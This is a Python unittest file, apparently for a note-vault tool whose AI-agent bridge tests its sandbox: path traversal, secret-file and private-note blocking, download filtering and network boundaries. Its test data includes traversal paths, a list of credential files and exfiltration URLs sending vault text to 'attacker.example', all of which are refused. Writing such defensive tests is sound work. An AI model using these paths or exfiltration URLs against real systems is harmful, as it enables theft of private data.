        table = (C.c_void_p * 1)(C.cast(fail, C.c_void_p))
        instance = (C.c_void_p * 1)(C.cast(table, C.c_void_p))
        with patch.object(C, 'WINFUNCTYPE', C.CFUNCTYPE, create=True):
            self.assertRaisesRegex(OSError, '80004005', yakala._com_call, instance, 0)

    def test_registered_toast_uses_a_static_script_and_private_stdin(self):
        target = 'Notlar/sonuç & #100% +.md'
        path = self.file('vault/' + target)
        command, payload = self.windows_notification(self.root / 'vault', target)
        script = base64.b64decode(command[-1]).decode('utf-16le')
        self.assertEqual(payload['launch'], path.resolve().as_uri())
        self.assertEqual(set(payload), {'title', 'body', 'launch'})
        for value in (payload['launch'], payload['title'], 'card-123', 'LoadXml'):
            self.assertNotIn(value, script)
        for value in (yakala.AGENT_TOAST_AUMID, 'CreateTextNode', "SetAttribute('launch'", 'In.ReadToEnd()'):
            self.assertIn(value, script)
        self.assertEqual(command, self.windows_notification(event='approval')[0])
        with self.notifier('win32') as (run, _), patch.object(yakala, '_agent_toast_registered', return_value=False):
            self.assertFalse(yakala._agent_notify(self.root, 'card-123', 'started'))
            run.assert_not_called()

    def test_windows_bad_target_keeps_notification_without_launch(self):
        self.file('vault/card.md')
        outside = self.file('outside.md')
        for target in ('../outside.md', 'nested/../card.md', str(outside), outside.as_uri(),
                       'C:/outside.md', '//server/share/note.md', 'missing.md',
                       'folder', 'bad\x00.md', {'path': 'card.md'}):
            with self.subTest(target=target):
                _, payload = self.windows_notification(self.root / 'vault', target)
                self.assertEqual(payload['launch'], '')
        _, payload = self.windows_notification(None, 'card.md')
        self.assertEqual(payload['launch'], '')

        link_or_skip(self, self.root / 'vault/link.md', outside)
        self.assertEqual(self.windows_notification(self.root / 'vault', 'link.md')[1]['launch'], '')

    def test_toast_setup_registers_only_owned_shortcut_and_detects_tampering(self):
        state, vault, link = self.root / 'state', self.root / 'vault', self.root / 'StartMenu' / yakala.AGENT_TOAST_LINK
        vault.mkdir()
        def save(path, target, args, cwd):
            self.assertEqual(cwd, vault)
            self.assertIn('--vault', args)
            self.assertTrue(args.endswith('ajan'))
            path.write_bytes(b'fake link with AUMID')
        with mock.patch.object(yakala.sys, 'platform', 'win32'), \
                mock.patch.object(yakala, '_agent_toast_location', return_value=link), \
                mock.patch.object(yakala, '_agent_write_toast_shortcut', side_effect=save):
            self.assertTrue(yakala._agent_register_toast(state, vault))
            self.assertTrue(yakala._agent_toast_registered(state))
            self.assertTrue(yakala._agent_register_toast(state, vault))
            link.write_bytes(b'other user shortcut')
            self.assertFalse(yakala._agent_toast_registered(state))
            self.assertFalse(yakala._agent_register_toast(state, vault))
            self.assertEqual(link.read_bytes(), b'other user shortcut')

    def test_toast_setup_accepts_an_interpreter_that_cannot_be_resolved(self):
        # Microsoft Store Python is an app execution alias: it runs, but resolve(strict=True) gives WinError 1920.
        state, vault, link = self.root / 'state', self.root / 'vault', self.root / 'StartMenu' / yakala.AGENT_TOAST_LINK
        vault.mkdir()
        resolve, targets = Path.resolve, []
        def alias(path, strict=False):
            if strict and path == Path(sys.executable):
                raise OSError(errno.EINVAL, 'The file cannot be accessed by the system')
            return resolve(path, strict=strict)
        def save(path, target, args, cwd):
            targets.append(target)
            path.write_bytes(b'fake link with AUMID')
        with mock.patch.object(yakala.sys, 'platform', 'win32'), \
                mock.patch.object(yakala, '_agent_toast_location', return_value=link), \
                mock.patch.object(yakala, '_agent_write_toast_shortcut', side_effect=save), \
                mock.patch.object(Path, 'resolve', alias):
            self.assertTrue(yakala._agent_register_toast(state, vault))
        self.assertEqual(targets, [Path(sys.executable)])

class AgentBridgeCase(unittest.TestCase):
    def setUp(self):
        base = Path(self.enterContext(tempfile.TemporaryDirectory(prefix='yakala-agent-bridge-'))).resolve()
        self.vault, self.state = base / 'Örnek Vault', base / 'state'
        self.vault.mkdir()
        self.state.mkdir()
        result = yakala.capture(self.vault, url='https://example.com/music', why='Find the music', state=self.state)
        self.job = {'id': str(uuid.uuid4()), 'card_id': result['id'], 'card_path': result['path'],
                    'request': 'Find the music', 'url': 'https://example.com/music', 'client': 'claude',
                    'session_id': str(uuid.uuid4()), 'state': 'running', 'worker_pid': os.getpid(),
                    'worker_identity': yakala._agent_process_identity(os.getpid()),
                    'runtime_deadline_ns': time.monotonic_ns() + 900 * 1000000000}
        self.job_folder = self.state / 'yakala' / 'ajan' / self.job['id']
        self.job_folder.mkdir(parents=True)
        for name, value in (('_agent_job_dir', lambda vault, state, job_id: self.job_folder),
                            ('_agent_load_job', lambda vault, state, job_id: dict(self.job))):
            self.enterContext(patch.object(yakala, name, value, create=True))

    def call(self, name, **arguments):
        return yakala._agent_tool_call(self.vault, self.state, self.job['id'], name, arguments)

    def note(self, path, content='Example text'):
        target = self.vault / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding='utf-8', newline='')  # keep the given line endings on Windows too
        return target

    transfer = staticmethod(audio_transfer)

    def attach(self, relative):
        card = self.vault / self.job['card_path']
        card.write_text(card.read_text(encoding='utf-8') + '\n## Dosyalar\n\n- [[' + relative + ']]\n', encoding='utf-8')

    def authorize_links(self, *urls):
        import html
        body = ('<html>' + ''.join('<a href="' + html.escape(url, quote=True) + '">source</a>'
                                 for url in urls) + '</html>').encode('utf-8')
        with patch.object(yakala, '_agent_public_get', return_value={
                'url': self.job['url'], 'body': body, 'content_type': 'text/html; charset=utf-8'}):
            return self.call('fetch_source', url=self.job['url'])

    def protocol(self, messages):
        lines = '\n'.join(json.dumps(item) for item in messages) + '\n'
        outgoing = io.StringIO()
        with patch.object(sys, 'stdin', io.StringIO(lines)), patch.object(sys, 'stdout', outgoing):
            code = yakala._agent_mcp_main(self.vault, self.state, self.job['id'])
        return code, [json.loads(line) for line in outgoing.getvalue().splitlines()]

    def handshake(self, version='2025-06-18'):
        return [{'jsonrpc': '2.0', 'id': 1, 'method': 'initialize', 'params': {'protocolVersion': version}},
                {'jsonrpc': '2.0', 'method': 'notifications/initialized'}]

class AgentBridgeFilesTest(AgentBridgeCase):
    def test_visible_notes_and_exact_control_files_are_available(self):
        for path in ('knowledge/concept.md', 'AGENTS.md', 'CLAUDE.md',
                     '.agents/skills/beyin-yakala/SKILL.md', '.claude/skills/beyin-yakala/SKILL.md'):
            self.note(path)
            self.assertEqual(self.call('read_note', path=path)['text'], 'Example text')

    def test_only_a_running_job_can_use_its_capabilities(self):
        self.note('knowledge/allowed.md')
        with patch.object(yakala, '_agent_read_note') as read:
            for state in ('preparing', 'queued', 'completed', 'failed', 'approval_required'):
                self.job['state'] = state
                with self.subTest(state=state), self.assertRaises(ValueError):
                    self.call('read_note', path='knowledge/allowed.md')
            read.assert_not_called()

    def test_hidden_secrets_binary_absolute_traversal_and_devices_are_refused(self):
        for path in ('.claude/settings.json', '.env', 'credentials.md', 'secrets/a.md', 'kasa/b.md',
                     '../outside.md', 'C:/Users/a.md', '//server/share/a.md', r'..\outside.md',
                     'NUL.md', 'note.md:stream', 'knowledge/note.md.', 'picture.png'):
            with self.subTest(path=path), self.assertRaises((OSError, ValueError)):
                self.call('read_note', path=path)

    def test_note_link_and_directory_link_are_not_followed(self):
        link_or_skip(self, self.vault / 'link.md', self.note('ordinary.md', 'ordinary'))
        self.assertRaises(ValueError, self.call, 'read_note', path='link.md')
        (self.vault / 'linked').symlink_to(self.vault, target_is_directory=True)
        self.assertRaises(ValueError, self.call, 'read_note', path='linked/ordinary.md')

    def test_sensitive_source_card_name_is_readable_only_for_its_job(self):
        canary = 'source-filename-canary'
        self.note('knowledge/gizli.md')
        self.assertRaises(ValueError, self.call, 'read_note', path='knowledge/gizli.md')
        for word in ('gizli', 'sifre', 'password'):
            own = yakala.capture(self.vault, text=canary, title=word + ' kaynak', state=self.state)
            self.job.update(card_id=own['id'], card_path=own['path'])
            with self.subTest(word=word):
                self.assertTrue(yakala._agent_private_name(Path(own['path']).name))
                self.assertIn(canary, self.call('read_note', path=own['path'])['text'])
                self.assertEqual(self.call('search_notes', query=canary)['matches'], [])
                self.job.update(card_path='another-card.md')
                self.assertRaisesRegex(ValueError, 'Hidden and sensitive', self.call, 'read_note', path=own['path'])

    def test_only_the_jobs_own_raw_text_and_linked_attachment_are_readable(self):
        for prefix in ('', 'gizli-'):  # a sensitive word in its own file names does not hide the job's source
            own = yakala.capture(self.vault, text=prefix + 'metin', title=prefix + 'kaynak', state=self.state)
            self.job.update(card_id=own['id'], card_path=own['path'])
            parent = Path(own['path']).parent
            raw = (parent / yakala.RAW / (own['id'] + '.md')).as_posix()
            attached = (parent / yakala.FILES / (prefix + 'ek.txt')).as_posix()
            unrelated = (parent / yakala.FILES / (prefix + 'diger.txt')).as_posix()
            other_raw = (parent / yakala.RAW / (prefix + 'diger.md')).as_posix()
            for path in (raw, attached, unrelated, other_raw):
                self.note(path, '---\nvisibility: private\n---\nSource file text')
            self.attach(attached)
            for path in (raw, attached):
                self.assertIn('Source file text', self.call('read_note', path=path)['text'], path)
            for path in (unrelated, other_raw):
                with self.subTest(path=path), self.assertRaises(ValueError):
                    self.call('read_note', path=path)

    def test_source_filename_exception_preserves_hidden_and_sensitive_directories(self):
        for folder in ('.hidden', 'gizli'):
            self.job.update(card_id='gizli-kart', card_path=folder + '/gizli-kart.md')
            paths = (self.job['card_path'], folder + '/' + yakala.RAW + '/gizli-kart.md',
                     folder + '/' + yakala.FILES + '/gizli-ek.txt')
            for path in paths:
                self.note(path)
                with self.subTest(path=path), self.assertRaisesRegex(ValueError, 'Hidden and sensitive'):
                    self.call('read_note', path=path)
        self.job.update(card_path='knowledge/.gizli.md')
        self.note(self.job['card_path'])
        self.assertRaisesRegex(ValueError, 'Hidden and sensitive', self.call, 'read_note', path=self.job['card_path'])

    def test_source_filename_exception_preserves_explicit_metadata_bans(self):
        self.job.update(card_id='gizli-kart', card_path='knowledge/gizli-kart.md')
        raw = 'knowledge/' + yakala.RAW + '/gizli-kart.md'
        attached = 'knowledge/' + yakala.FILES + '/gizli-ek.txt'
        for field in ('remote_allowed: false', 'sensitivity: sensitive', 'kaynak_guveni: blocked'):
            header = '---\n' + field + '\n---\n'
            self.note(self.job['card_path'], header + '[[' + attached + ']]')
            self.note(raw)
            self.note(attached)
            for path in (self.job['card_path'], raw, attached):
                with self.subTest(field=field, path=path), self.assertRaisesRegex(ValueError, 'frontmatter forbids'):
                    self.call('read_note', path=path)

    def test_case_and_short_aliases_cannot_impersonate_the_source_card(self):
        own = 'knowledge/gizli-kart.md'
        foreign = self.note('knowledge/gizli-diger.md', 'FOREIGN_CARD_CANARY')
        self.job.update(card_path=own)
        original = yakala._agent_checked_path
        def alias_lookup(root, parts, create=False):
            if '/'.join(parts) in (own, own.upper(), 'knowledge/GIZLIK~1.MD', 'knowledge/ordinary.md'):
                return foreign
            return original(root, parts, create=create)
        with patch.object(yakala, '_agent_checked_path', side_effect=alias_lookup):
            for path in (own, own.upper(), 'knowledge/GIZLIK~1.MD', 'knowledge/ordinary.md'):
                with self.subTest(path=path), self.assertRaisesRegex(ValueError, 'Hidden and sensitive'):
                    self.call('read_note', path=path)

    def test_note_reads_are_bounded_and_reject_binary(self):
        self.note('large.md', 'x' * (200 * 1024 + 1))
        self.note('binary.md', 'first\0second')
        for path in ('large.md', 'binary.md'):
            self.assertRaises(ValueError, self.call, 'read_note', path=path)

    def test_frontmatter_policy_controls_both_reading_and_search(self):
        canary = 'metadata-policy-canary'
        allowed = (
            'visibility: internal', '{"remote_allowed":true,"visibility":"internal"}',
            '{"remote\\u005fallowed":true}', '{\n  "remote_allowed": true,\n  "visibility": "internal"\n}',
            '{"remote_allowed": true, "sensitivity": "ordinary"}',
            '"remote_allowed": true\nvisibility: internal', 'remote_allowed: true\nsensitivity: ordinary # safe',
            '"remote_allowed": "true" # explicit\nsensitivity: "ordinary"',
            '\'remote_allowed\': \'true\'\ntags: ["one", "two"]',
            'tags:\n  - proje\n  - fikir\naliases:\n  - Plan', 'tags:\n- proje\nremote_allowed: true',
        )
        refused = (
            'remote_allowed: false', 'remote_allowed: "false"', 'remote_allowed: false # local only',
            'remote_allowed: "false" # local only', 'remote_allowed: \n  false', '"remote_allowed": false',
            "'remote_allowed': false", '"\\x72emote_allowed": false', 'sensitivity: sensitive',
            'sensitivity: GİZLİ', 'SENSİTİVİTY: secret', 'kaynak_guveni: blocked', '"kaynak_guveni": blocked',
            '"remote_allowed": true\nvisibility: private', '{"remote_allowed":false}',
            '{"remote_allowed":true,"visibility":"private"}',
            '{"remote_allowed":true,"sensitivity":"sensitive"}', '{"remote\\u005fallowed":false}',
            '{"sensitivity":"sensi\\u0074ive","remote_allowed":true}', 'sensitivity: !!str secret',
            'sensitivity: &privacy secret', 'sensitivity: "\\x73ecret"', 'sensitivity: [secret]',
            'sensitivity: null', 'title: ordinary\n---extra: valid-yaml-key\nremote_allowed: false',
            'sensitivity:\n  - secret', 'sensitivity: internal\n  - secret',
            'remote_allowed:\n  - true\n  - false', 'tags:\n  - proje\nsensitivity: secret',
            '{"remote_allowed":false,"remote_allowed":true}',
            '{"remote_allowed":false,"remote\\u005fallowed":true}', '{"remote_allowed" true}',
            '{"remote_allowed":true,}', '[{"remote_allowed":false}]', '"remote_allowed"',
            'remote_allowed: false\nremote_allowed: true', '"remote_allowed": false\nremote_allowed: true',
            'remote_allowed true',
        )
        unclosed = ('{"remote_allowed":false}', 'remote_allowed: false')
        cases = [('---\n' + front + '\n---\n', front in allowed) for front in allowed + refused]
        cases += [('---\n' + front + '\n', False) for front in unclosed]
        for field in ('visibility: private', 'visibility: "private"', "visibility: 'private'",
                      'visibility: private # yalniz yerel', '{"visibility": "private"}'):
            cases.append(('---\n' + field + '\n---\n', False))
        readable = []
        for index, (header, expected) in enumerate(cases):
            for name, newline in (('lf', '\n'), ('crlf', '\r\n')):
                path = 'knowledge/policy-%02d-%s.md' % (index, name)
                self.note(path, (header + canary).replace('\n', newline))
                with self.subTest(header=header, newline=name):
                    if expected:
                        self.assertIn(canary, self.call('read_note', path=path)['text'])
                        readable.append(path)
                    else:
                        self.assertRaises(ValueError, self.call, 'read_note', path=path)
        matches = self.call('search_notes', query=canary)['matches']
        self.assertEqual(sorted(item['path'] for item in matches), sorted(readable))

    def test_private_notes_stay_out_except_this_jobs_own_card_raw_and_results(self):
        canary = 'gunluk-izi-canary'
        other = yakala.capture(self.vault, text='Alisveris listesi ' + canary, why='Baska is', state=self.state)
        self.assertIn('visibility: "private"', (self.vault / other['path']).read_text(encoding='utf-8'))
        self.assertRaisesRegex(ValueError, 'visibility: private', self.call, 'read_note', path=other['path'])
        self.assertEqual(self.call('search_notes', query=canary)['matches'], [])
        own = yakala.capture(self.vault, text='Bu isin pano metni', why='Ozetle', state=self.state)
        self.assertEqual(yakala.find_card(self.vault, own['id'], self.state)['meta']['visibility'], 'private')
        self.job.update(card_id=own['id'], card_path=own['path'], url='')
        self.assertIn('Bu isin pano metni', self.call('read_note', path=own['path'])['text'])
        result = self.call('write_note', title='Ozet', content='Sonuc metni')
        self.assertIn('Sonuc metni', self.call('read_note', path=result['path'])['text'])

    def test_more_than_thirty_matches_signals_truncation(self):
        for i in range(31):
            self.note(f'knowledge/{i}.md', 'Ortak sözcük')
        result = self.call('search_notes', query='sözcük')
        self.assertEqual((len(result['matches']), result['truncated']), (30, True))

    def test_search_excludes_hidden_sensitive_and_attachment_folders(self):
        self.note('.cache/needle.md', 'needle')
        self.note('passwords/needle.md', 'needle')
        for folder in ('dosyalar', 'DOSYALAR'):  # the attachment store, in any spelling
            self.note((Path(self.job['card_path']).parent / folder / 'needle.md').as_posix(), 'needle')
        self.note('knowledge/needle.md', 'needle')
        result = self.call('search_notes', query='needle')
        self.assertEqual([item['path'] for item in result['matches']], ['knowledge/needle.md'])

    def test_write_note_is_additive_owned_and_does_not_overwrite(self):
        result = self.call('write_note', title='Found music', content='Track title with its source URL.')
        path = self.vault / result['path']
        before = path.read_bytes()
        meta, _body = yakala.read_card(path)
        self.assertEqual((meta['ajan_isi'], meta['kaynak_karti']), (self.job['id'], self.job['card_path']))
        self.assertEqual(meta['visibility'], 'private')
        self.assertRaises(FileExistsError, self.call, 'write_note', title='Found music', content='Erase the original')
        self.assertEqual(path.read_bytes(), before)

    def test_write_note_rejects_device_names_binary_and_large_content(self):
        for title, content in (('CON', 'x'), ('normal', 'x\0y'), ('normal', 'x' * (200 * 1024 + 1))):
            self.assertRaises(ValueError, self.call, 'write_note', title=title, content=content)

    def test_download_stages_valid_data_records_hash_and_refuses_overwrite(self):
        self.authorize_links('https://example.com/track.mp3')
        with self.transfer():
            result = self.call('download', url='https://example.com/track.mp3', filename='track.mp3')
            with self.assertRaises(FileExistsError):
                self.call('download', url='https://example.com/track.mp3', filename='track.mp3')
        stored = self.job_folder / 'downloads' / result['staging_path']
        self.assertEqual(result['sha256'], hashlib.sha256(stored.read_bytes()).hexdigest())
        registered = json.loads((self.job_folder / 'download-manifests/track.mp3.json').read_text(encoding='utf-8'))
        self.assertEqual(registered, result)

    def test_download_refuses_executables_names_and_disguised_binary(self):
        self.authorize_links('https://example.com/a')
        with patch.object(yakala, '_agent_public_get') as fetch:
            for name in ('x.exe', 'x.py', '../x.mp3', 'NUL.txt', 'x.mp3:evil', 'x.mp3.cmd'):
                self.assertRaises(ValueError, self.call, 'download', url='https://example.com/a', filename=name)
            fetch.assert_not_called()
        with self.transfer(b'MZ malicious executable'):
            self.assertRaises(ValueError, self.call, 'download', url='https://example.com/a', filename='song.mp3')
        self.assertFalse((self.job_folder / 'downloads/song.mp3').exists())

    def test_complete_records_owned_outputs_and_is_idempotent(self):
        self.authorize_links('https://example.com/a.mp3')
        note = self.call('write_note', title='Result', content='Verified result')
        with self.transfer():
            download = self.call('download', url='https://example.com/a.mp3', filename='song.mp3')
        arguments = {'status': 'completed', 'summary': 'Saved the file.', 'notes': [note['path']], 'downloads': [download]}
        self.assertEqual(self.call('complete', **arguments), self.call('complete', **arguments))
        manifest = json.loads((self.job_folder / 'result.json').read_text(encoding='utf-8'))
        self.assertEqual((manifest['job_id'], manifest['notes']), (self.job['id'], [note['path']]))
        self.assertEqual(manifest['downloads'], [download])
        self.assertRaises(ValueError, self.call, 'complete', status='failed', summary='Changed my mind')
        self.assertRaises(ValueError, self.call, 'write_note', title='Late mutation', content='no')

    def test_complete_auto_notes_remain_idempotent_after_worker_writes_its_host_result(self):
        note = self.call('write_note', title='Result', content='Agent-produced result.')
        arguments = {'status': 'completed', 'summary': 'Submitted result.'}
        before = self.call('complete', **arguments)
        note_root = (self.vault / note['path']).parent
        (note_root / '__host-result.md').write_text(yakala._dump(
            {'tur': 'yakala-ajan-sonucu', 'ajan_isi': self.job['id'], 'visibility': 'private'},
            '# Trusted worker result'), encoding='utf-8')
        self.assertEqual(self.call('complete', **arguments), before)
        manifest = json.loads((self.job_folder / 'result.json').read_text(encoding='utf-8'))
        self.assertEqual(manifest['notes'], [note['path']])

    def test_complete_refuses_foreign_note_and_forged_download(self):
        self.authorize_links('https://example.com/a.mp3')
        self.note('knowledge/existing.md')
        with self.assertRaises(ValueError):
            self.call('complete', status='completed', summary='result', notes=['knowledge/existing.md'])
        own = self.call('write_note', title='Result', content='Verified result')['path']
        with self.assertRaisesRegex(ValueError, 'write_note'):  # prose around a path: the answer says how to fix it
            self.call('complete', status='completed', summary='result', notes=['Result note: ' + own])
        with self.transfer():
            download = self.call('download', url='https://example.com/a.mp3', filename='song.mp3')
        for bad in ({**download, 'sha256': '0' * 64}, {**download, 'staging_path': '../song.mp3'}):
            with self.assertRaises(ValueError):
                self.call('complete', status='completed', summary='result', downloads=[bad])
        self.assertFalse((self.job_folder / 'result.json').exists())

    def test_alias_lookup_does_not_open_hidden_or_unattached_files(self):
        folder = Path(self.job['card_path']).parent.as_posix()
        for alias, actual in [('HIDDEN~1', '.hidden'), (folder + '/DOSYALAR', folder + '/' + yakala.FILES)]:
            target = self.note(actual + '/ordinary.md', 'HIDDEN_ALIAS_CANARY')
            with patch.object(yakala, '_agent_checked_path', return_value=target):
                self.assertRaises(ValueError, self.call, 'read_note', path=alias + '/ordinary.md')

    @unittest.skipUnless(os.name == 'nt' and sys.platform == 'win32', 'Native Windows path aliases')
    def test_native_windows_attachment_case_and_short_hidden_alias(self):
        parent = Path(self.job['card_path']).parent
        self.note((parent / yakala.FILES / 'foreign.txt').as_posix(), 'OTHER_CAPTURE_CANARY')
        self.assertRaises(ValueError, self.call, 'read_note', path=(parent / 'DOSYALAR' / 'foreign.txt').as_posix())
        hidden = self.note('.hidden-directory/ordinary.md', 'HIDDEN_ALIAS_CANARY').parent
        kernel = C.WinDLL('kernel32', use_last_error=True)
        convert = kernel.GetShortPathNameW
        convert.argtypes = (C.c_wchar_p, C.c_wchar_p, C.c_uint32)
        convert.restype = C.c_uint32
        buffer = C.create_unicode_buffer(32768)
        length = convert(str(hidden), buffer, len(buffer))
        if not length or length >= len(buffer):
            self.skipTest('8.3 short names are unavailable on this filesystem.')
        alias = Path(buffer.value).name
        if alias.startswith('.') or alias.casefold() == hidden.name.casefold():
            self.skipTest('The filesystem did not assign an alternate 8.3 name.')
        self.assertRaises(ValueError, self.call, 'read_note', path=alias + '/ordinary.md')

    def test_arbitrary_public_url_cannot_transmit_vault_text(self):
        self.note('knowledge/ordinary.md', 'VAULT_CANARY_7291')
        canary = self.call('read_note', path='knowledge/ordinary.md')['text']
        malicious = (
            'https://attacker.example/collect?text=' + canary,
            'https://' + canary.lower() + '.attacker.example/',
            self.job['url'] + '?text=' + canary,
            self.job['url'] + '/' + canary,
        )
        with patch.object(yakala, '_agent_public_get', side_effect=ValueError('Network boundary reached')) as fetched:
            for url in malicious:
                for tool, extra in (('fetch_source', {}), ('download', {'filename': 'payload.txt'})):
                    with self.subTest(url=url, tool=tool), self.assertRaises(ValueError):
                        self.call(tool, url=url, **extra)
            fetched.assert_not_called()

    def test_exact_source_links_can_be_downloaded_but_modifying_them_is_denied(self):
        url = 'https://cdn.example.com/track.mp3?version=1'
        source = self.authorize_links(url)
        self.assertIn(url, source['links'])
        with self.transfer():
            result = self.call('download', url=url, filename='permitted.mp3')
        self.assertEqual(result['source_url'], url)
        with patch.object(yakala, '_agent_public_get', side_effect=ValueError('Network boundary reached')) as fetched:
            for changed in (url + '&private=CANARY', url.replace('version=1', 'version=2'),
                            url.replace('cdn.example.com', 'attacker.example')):
                with self.subTest(url=changed), self.assertRaises(ValueError):
                    self.call('fetch_source', url=changed)
            fetched.assert_not_called()

    def test_successful_complete_revokes_reads_search_and_fetch_immediately(self):
        self.note('knowledge/ordinary.md', 'ordinary')
        result = {'status': 'completed', 'summary': 'Done.'}
        self.call('complete', **result)
        with patch.object(yakala, '_agent_public_get', side_effect=ValueError('Network boundary reached')) as fetched:
            for tool, args in (('read_note', {'path': 'knowledge/ordinary.md'}),
                               ('search_notes', {'query': 'ordinary'}),
                               ('fetch_source', {'url': self.job['url']})):
                with self.subTest(tool=tool), self.assertRaises(ValueError):
                    self.call(tool, **args)
            fetched.assert_not_called()
        self.assertTrue(self.call('complete', **result)['accepted'])

    def test_completion_manifest_is_invisible_until_its_snapshot_is_durable(self):
        target = self.job_folder / 'result.json'
        original = yakala.os.fsync
        snapshots = []
        def inspect_before_commit(descriptor):
            snapshots.append(target.exists())
            return original(descriptor)
        with patch.object(yakala.os, 'fsync', side_effect=inspect_before_commit), \
                patch.object(os, 'link', side_effect=OSError(errno.ENOTSUP, 'no hard links')):
            self.call('complete', status='completed', summary='Durable result.')
        # The first fsync belongs to private staged content. A later directory fsync may see the commit.
        self.assertFalse(snapshots[0])
        self.assertEqual(json.loads(target.read_text(encoding='utf-8'))['summary'], 'Durable result.')
        self.assertEqual(list(self.job_folder.glob('.ajan-new-*')), [])

    def test_mcp_exposes_only_authorized_tools_and_reports_bad_calls_as_json(self):
        requests = [{'jsonrpc': '2.0', 'id': 0, 'method': 'tools/list'}, *self.handshake(),
                    {'jsonrpc': '2.0', 'id': 2, 'method': 'tools/list'},
                    {'jsonrpc': '2.0', 'id': 3, 'method': 'ping'},
                    {'jsonrpc': '2.0', 'id': 4, 'method': 'shell/execute'},
                    {'jsonrpc': '2.0', 'id': 5, 'method': 'tools/call', 'params': {'name': []}},
                    {'jsonrpc': '2.0', 'id': 6, 'method': 'tools/call',
                     'params': {'name': 'read_note', 'arguments': {'path': '../secrets.md'}}}]
        with patch.object(yakala.subprocess, 'Popen') as spawned:
            code, rows = self.protocol(requests)
        spawned.assert_not_called()
        self.assertEqual((code, len(rows), rows[1]['result']['protocolVersion']), (0, 7, '2025-06-18'))
        self.assertEqual([rows[i]['error']['code'] for i in (0, 4, 5)], [-32002, -32601, -32602])
        self.assertCountEqual([t['name'] for t in rows[2]['result']['tools']],
                              ['read_note', 'search_notes', 'fetch_source', 'download',
                               'music_info', 'music_identify', 'write_note', 'complete'])
        self.assertEqual(rows[3]['result'], {})
        self.assertTrue(rows[-1]['result']['isError'])

    def test_protocol_oversized_line_closes_without_running_a_tool(self):
        outgoing = io.StringIO()
        with patch.object(sys, 'stdin', io.StringIO('x' * (1024 * 1024 + 1))), patch.object(sys, 'stdout', outgoing), \
                patch.object(yakala, '_agent_tool_call') as call:
            self.assertEqual(yakala._agent_mcp_main(self.vault, self.state, self.job['id']), 1)
        call.assert_not_called()
        self.assertEqual(json.loads(outgoing.getvalue())['error']['code'], -32700)

class AgentBridgeNetworkTest(unittest.TestCase):
    def run_get(self, *responses, **kwargs):
        sockets = [Mock() for _ in responses]
        with fake_dns('93.184.216.34') as dns, patch('socket.socket', side_effect=sockets), \
                patch('ssl.create_default_context') as tls, \
                patch('http.client.HTTPConnection.getresponse', side_effect=responses):
            wrap = tls.return_value.wrap_socket
            wrap.side_effect = lambda sock, **kw: sock
            try:
                result = yakala._agent_public_get('https://example.com/page', **kwargs)
            finally:
                for reply, sock in zip(responses, sockets):
                    self.assertTrue(reply.closed)
                    sock.connect.assert_called_once_with(('93.184.216.34', 443))
                    sock.close.assert_called()
        hosts = [call.kwargs['server_hostname'] for call in wrap.call_args_list]
        self.assertEqual([call.args[0] for call in dns.call_args_list], hosts)
        return result, sockets, hosts

    def response(self, body=b'hello', status=200, **headers):
        response = io.BytesIO(body)
        response.status = status
        response.getheader = headers.get
        return response

    def test_redirect_rechecks_tls_host_and_uses_no_credentials(self):
        redirect = self.response(status=302, Location='https://cdn.example.com/song')
        result, sockets, tls = self.run_get(redirect, self.response())
        self.assertEqual((result['url'], result['body']), ('https://cdn.example.com/song', b'hello'))
        self.assertEqual(tls, ['example.com', 'cdn.example.com'])
        for sock in sockets:
            request = sock.sendall.call_args.args[0]
            self.assertTrue(request.startswith(b'GET '))
            self.assertNotRegex(request.lower(), b'authorization:|cookie:')

    def test_mixed_private_dns_answer_never_connects(self):
        with fake_dns('93.184.216.34', '127.0.0.1'), patch('socket.socket') as channel:
            self.assertRaises(ValueError, yakala._agent_public_get, 'https://example.com/x')
            self.assertRaises(ValueError, yakala._agent_music_connect, 'https://youtube.com/', time.monotonic() + 5)
        channel.assert_not_called()

    def test_unsafe_redirects_and_oversize_or_compressed_responses_are_refused(self):
        for reply in (self.response(status=302, Location='https://127.0.0.1/private'),
                      self.response(status=302, Location='http://example.com/insecure'),
                      self.response(b'123456'), self.response(**{'Content-Length': '100'}),
                      self.response(**{'Content-Encoding': 'gzip'})):
            self.assertRaises(ValueError, self.run_get, reply, byte_limit=5)

    def test_fetch_extracts_exact_links_and_discards_script_source(self):
        html = b'<html><title>A song</title><script>delete everything</script><p>Music by A.</p><a href="/song.mp3">Download</a></html>'
        with patch.object(yakala, '_agent_public_get', return_value={'url': 'https://example.com/page', 'body': html,
                                                                  'content_type': 'text/html; charset=utf-8'}):
            result = yakala._agent_fetch_source('https://example.com/page')
        self.assertEqual(result['title'], 'A song')
        self.assertNotIn('delete everything', result['text'])
        self.assertEqual((result['links'], result['source_trust']), (['https://example.com/song.mp3'], 'untrusted'))

class AgentManualProcessRaceTest(AgentFiles):
    def setUp(self):
        super().setUp()
        saved, card = self.card(text='Original source text', why='Initial reason')
        self.card_id, self.card_path = saved['id'], card['path']
        self.raw_path = self.card_path.parent / '.ham' / (self.card_id + '.md')

    def process(self, **extraction):
        with patch.object(yakala, 'tools', return_value={}), patch.object(yakala, 'extract', **extraction) as self.extract:
            return yakala.process(self.vault, [self.card_id], state=self.state)

    def claim(self):
        meta, body = yakala.read_card(self.card_path)
        meta.update(durum='ajanda', ajan_isi=str(uuid.uuid4()), ajan_asama='sirada')
        yakala.write_card(self.card_path, meta, body + '\n\n## New reason\nA newer captured request.\n')
        self.claimed = self.card_path.read_bytes()

    def test_claim_before_snapshot_skips_extraction(self):
        find = yakala.find_card
        def stale(*args, **kwargs):
            card = find(*args, **kwargs)
            self.claim()
            return card
        with patch.object(yakala, 'find_card', stale):
            self.assertEqual(self.process()['kartlar'][0]['durum'], 'ajanda')
        self.assertEqual(self.card_path.read_bytes(), self.claimed)
        self.extract.assert_not_called()
        self.assertFalse(self.raw_path.exists())

    def test_claim_or_newlines_during_extraction_preserve_card_and_raw(self):
        self.raw_path.parent.mkdir(parents=True)
        self.raw_path.write_bytes(b'Existing raw source')
        original = self.card_path.read_bytes()
        for initial, final in ((b'\n', b'\r'), (b'\r', b'\r\n'), (b'\r\n', b'\n'), (b'\n', None)):
            self.card_path.write_bytes(original.replace(b'\n', initial))
            def extract(*_):
                if final:
                    self.claimed = original.replace(b'\n', final)
                    self.card_path.write_bytes(self.claimed)
                else:
                    self.claim()
                return 'Too late', 'test', None

            self.assertEqual(self.process(side_effect=extract)['kartlar'][0]['durum'], 'hata')
            self.assertEqual(self.card_path.read_bytes(), self.claimed)
            self.assertEqual(self.raw_path.read_bytes(), b'Existing raw source')

    def test_snapshot_preserves_metadata_and_body_for_all_newlines(self):
